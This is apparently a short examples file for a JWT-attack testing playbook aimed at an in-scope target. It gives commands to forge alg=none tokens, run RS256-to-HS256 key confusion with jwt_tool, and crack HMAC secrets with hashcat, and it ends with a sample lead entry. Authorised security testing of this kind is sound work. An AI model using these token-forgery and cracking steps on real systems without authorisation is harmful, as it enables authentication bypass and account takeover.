# jwt-attacks — Examples

Target `app.target.com` in scope, JWT in your own session cookie.

## Example 1 — Decode + alg=none

```bash
TOKEN=$(cat /tmp/token)
echo "$TOKEN" | cut -d. -f1 | tr '_-' '/+' | base64 -d 2>/dev/null | jq .   # header
echo "$TOKEN" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | jq .   # payload

# alg=none (policy permitting):
python3 -m jwt_tool "$TOKEN" none 2>/dev/null
# send the none-token, check if /api/me still returns 200
```

## Example 2 — RS256→HS256 confusion

```bash
# fetch public key
curl -s "https://app.target.com/.well-known/jwks.json" | jq .
python3 -m jwt_tool "$TOKEN" RS256toHS256 2>/dev/null   # uses public key as HMAC secret
```

## Example 3 — Weak secret crack (own token only)

```bash
echo "$TOKEN" > /tmp/jwt.txt
hashcat -m 16500 /tmp/jwt.txt /usr/share/wordlists/rockyou.txt --quiet 2>/dev/null
```

## Example 4 — Lead entry

```json
{ "flow": "jwt", "endpoint": "https://app.target.com/api/me", "issue": "alg=none accepted",
  "evidence": "unsigned token returns 200 with own claims", "severity_hint": "high" }
```

Log to `jwt-leads.json` + `notes/session-<date>.md`.
